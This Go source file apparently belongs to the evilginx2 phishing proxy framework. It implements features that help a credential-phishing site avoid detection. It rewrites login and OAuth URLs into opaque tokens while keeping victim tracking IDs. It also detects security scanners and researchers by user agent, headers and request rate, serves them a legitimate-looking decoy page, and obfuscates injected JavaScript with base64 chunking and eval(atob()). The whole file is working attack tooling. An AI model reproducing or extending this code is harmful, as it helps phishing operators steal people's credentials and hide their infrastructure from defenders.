package core

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"math/rand"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/elazarl/goproxy"
	"github.com/kgretzky/evilginx2/log"
)

var OBFUSCATION_LEVELS = []string{"off", "low", "medium", "high", "ultra"}

var botUAIndicators = []string{
	"headlesschrome", "phantomjs", "selenium", "puppeteer",
	"curl/", "wget/", "python-requests", "go-http-client",
	"scrapy", "nikto", "sqlmap", "nmap", "masscan", "zgrab",
	"censys", "shodan", "bot", "crawler", "spider",
}

// =====================
// Tier 2: URL rewriting
// =====================

func (p *HttpProxy) storeRewriteToken(path, query string) string {
	full := path
	if query != "" {
		full += "?" + query
	}
	h := sha256.Sum256([]byte(full))
	token := hex.EncodeToString(h[:8])

	p.rw_mtx.Lock()
	p.rw_tokens[token] = full
	p.rw_mtx.Unlock()
	return token
}

func (p *HttpProxy) resolveRewriteToken(token string) (string, bool) {
	p.rw_mtx.Lock()
	defer p.rw_mtx.Unlock()
	full, ok := p.rw_tokens[token]
	return full, ok
}

func looksLikeAuthPath(path string) bool {
	lp := strings.ToLower(path)
	for _, seg := range []string{
		"/login", "/signin", "/authorize", "/oauth", "/auth",
		"/sso", "/adfs", "/common/oauth2", "/common/oauth",
	} {
		if strings.Contains(lp, seg) {
			return true
		}
	}
	return false
}

// rewriteURLs rewrites client-visible URLs in served bodies so their path is
// replaced with /r/<token>. The rid tracking parameter is preserved.
func (p *HttpProxy) rewriteURLs(pl *Phishlet, body []byte) []byte {
	if !p.cfg.GetRewriteUrls() || pl == nil {
		return body
	}
	phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
	if !ok || phishDomain == "" {
		return body
	}
	var hosts []string
	for _, ph := range pl.proxyHosts {
		hosts = append(hosts, strings.ToLower(combineHost(ph.phish_subdomain, phishDomain)))
	}

	re := regexp.MustCompile(`https?://[^\s"'<>]+`)
	return []byte(re.ReplaceAllStringFunc(string(body), func(raw string) string {
		trimmed := strings.TrimRight(raw, `,);`)
		trailing := raw[len(trimmed):]
		u, err := url.Parse(trimmed)
		if err != nil {
			return raw
		}
		host := strings.ToLower(u.Hostname())
		matched := false
		for _, h := range hosts {
			if host == h {
				matched = true
				break
			}
		}
		if !matched || !looksLikeAuthPath(u.Path) {
			return raw
		}
		if strings.HasPrefix(u.Path, "/r/") {
			return raw
		}
		rid := u.Query().Get("rid")
		token := p.storeRewriteToken(u.Path, u.RawQuery)
		u.Path = "/r/" + token
		u.RawQuery = ""
		if rid != "" {
			u.RawQuery = "rid=" + url.QueryEscape(rid)
		}
		return u.String() + trailing
	}))
}

// =====================
// Tier 2: Botguard
// =====================

func isStaticAsset(path string) bool {
	lp := strings.ToLower(path)
	if strings.HasPrefix(lp, "/s/") {
		return true
	}
	for _, ext := range []string{
		".css", ".js", ".png", ".jpg", ".jpeg", ".gif", ".svg",
		".ico", ".woff", ".woff2", ".ttf", ".eot", ".map",
	} {
		if strings.HasSuffix(lp, ext) {
			return true
		}
	}
	return false
}

// botguardCheck returns true when the request should be treated as a bot or
// scanner. It combines UA/header heuristics with per-IP request-velocity
// analysis. Static assets and whitelisted/session IPs are exempt.
func (p *HttpProxy) botguardCheck(req *http.Request, from_ip string, pl *Phishlet) bool {
	if !p.cfg.GetBotguard() {
		return false
	}
	if isStaticAsset(req.URL.Path) {
		return false
	}
	if pl != nil && p.isWhitelistedIP(from_ip, pl.Name) {
		return false
	}

	ua := strings.ToLower(req.UserAgent())
	for _, ind := range botUAIndicators {
		if strings.Contains(ua, ind) {
			log.Debug("botguard: UA indicator '%s' matched for %s", ind, from_ip)
			return true
		}
	}
	if req.Header.Get("Accept-Language") == "" {
		log.Debug("botguard: missing Accept-Language for %s", from_ip)
		return true
	}
	return p.botguardIPVelocity(from_ip, req.URL.Path)
}

func (p *HttpProxy) botguardIPVelocity(ip, path string) bool {
	p.bg_mtx.Lock()
	defer p.bg_mtx.Unlock()

	now := time.Now().Unix()
	if p.bg_ip_paths == nil {
		p.bg_ip_paths = make(map[string]map[string]int64)
	}
	paths, ok := p.bg_ip_paths[ip]
	if !ok {
		paths = make(map[string]int64)
		p.bg_ip_paths[ip] = paths
	}
	paths[path] = now

	for k, t := range paths {
		if now-t > 60 {
			delete(paths, k)
		}
	}
	if len(paths) > 15 {
		log.Debug("botguard: IP velocity exceeded (%d distinct paths) for %s", len(paths), ip)
		return true
	}
	return false
}

// serveDecoy reverse-proxies the configured decoy site so the visitor sees a
// legitimate-looking page on the phishing domain instead of a redirect or 403.
func (p *HttpProxy) serveDecoy(req *http.Request) (*http.Request, *http.Response) {
	decoyURL := p.cfg.general.UnauthUrl
	if pl := p.getPhishletByPhishHost(req.Host); pl != nil {
		if u, ok := p.cfg.GetSiteUnauthUrl(pl.Name); ok && u != "" {
			decoyURL = u
		}
	}
	if decoyURL == "" {
		resp := goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
		return req, resp
	}

	client := &http.Client{Timeout: 15 * time.Second}
	upstream, err := client.Get(decoyURL)
	if err != nil {
		log.Debug("decoy: fetch failed: %v", err)
		resp := goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
		return req, resp
	}
	defer upstream.Body.Close()

	body, err := io.ReadAll(upstream.Body)
	if err != nil {
		resp := goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
		return req, resp
	}

	ct := upstream.Header.Get("Content-Type")
	if ct == "" {
		ct = "text/html"
	}
	newResp := goproxy.NewResponse(req, ct, upstream.StatusCode, string(body))
	return req, newResp
}

// =====================
// Tier 2: Obfuscation
// =====================

func stripJSComments(s string) string {
	// strip /* ... */ and // ... comments conservatively
	reBlock := regexp.MustCompile(`/\*[\s\S]*?\*/`)
	s = reBlock.ReplaceAllString(s, "")
	reLine := regexp.MustCompile(`(?m)//[^\n]*$`)
	s = reLine.ReplaceAllString(s, "")
	reSpace := regexp.MustCompile(`\s+`)
	s = reSpace.ReplaceAllString(s, " ")
	return strings.TrimSpace(s)
}

func obfuscateJSChunked(script string, withDecoys bool) string {
	b64 := base64.StdEncoding.EncodeToString([]byte(script))
	const chunkSize = 6
	var chunks []string
	for i := 0; i < len(b64); i += chunkSize {
		end := i + chunkSize
		if end > len(b64) {
			end = len(b64)
		}
		chunks = append(chunks, b64[i:end])
	}
	n := len(chunks)
	rng := rand.New(rand.NewSource(time.Now().UnixNano()))
	perm := rng.Perm(n)

	var arrParts, ordParts []string
	for _, idx := range perm {
		arrParts = append(arrParts, "'"+chunks[idx]+"'")
	}
	for i := 0; i < n; i++ {
		for k, v := range perm {
			if v == i {
				ordParts = append(ordParts, strconv.Itoa(k))
				break
			}
		}
	}
	js := "var _a=[" + strings.Join(arrParts, ",") + "];" +
		"var _o=[" + strings.Join(ordParts, ",") + "];" +
		"var _s='';for(var i=0;i<_o.length;i++)_s+=_a[_o[i]];" +
		"eval(atob(_s));"
	if withDecoys {
		js = "function _d(){return 0};" + js + ";_d();"
	}
	return js
}

// obfuscateJS applies the configured obfuscation level to an injected script.
func obfuscateJS(script, level string) string {
	switch level {
	case "low":
		return stripJSComments(script)
	case "medium":
		b64 := base64.StdEncoding.EncodeToString([]byte(script))
		return "eval(atob('" + b64 + "'));"
	case "high":
		return obfuscateJSChunked(script, false)
	case "ultra":
		return obfuscateJSChunked(script, true)
	default:
		return script
	}
}

// obfuscateHTML strips HTML comments and collapses inter-tag whitespace.
func obfuscateHTML(body []byte) []byte {
	s := string(body)
	s = regexp.MustCompile(`<!--[\s\S]*?-->`).ReplaceAllString(s, "")
	s = regexp.MustCompile(`>\s+<`).ReplaceAllString(s, "><")
	return []byte(s)
}

// formatObfuscationLevels is a small helper for help output / error messages.
func formatObfuscationLevels() string {
	return fmt.Sprintf("%v", OBFUSCATION_LEVELS)
}
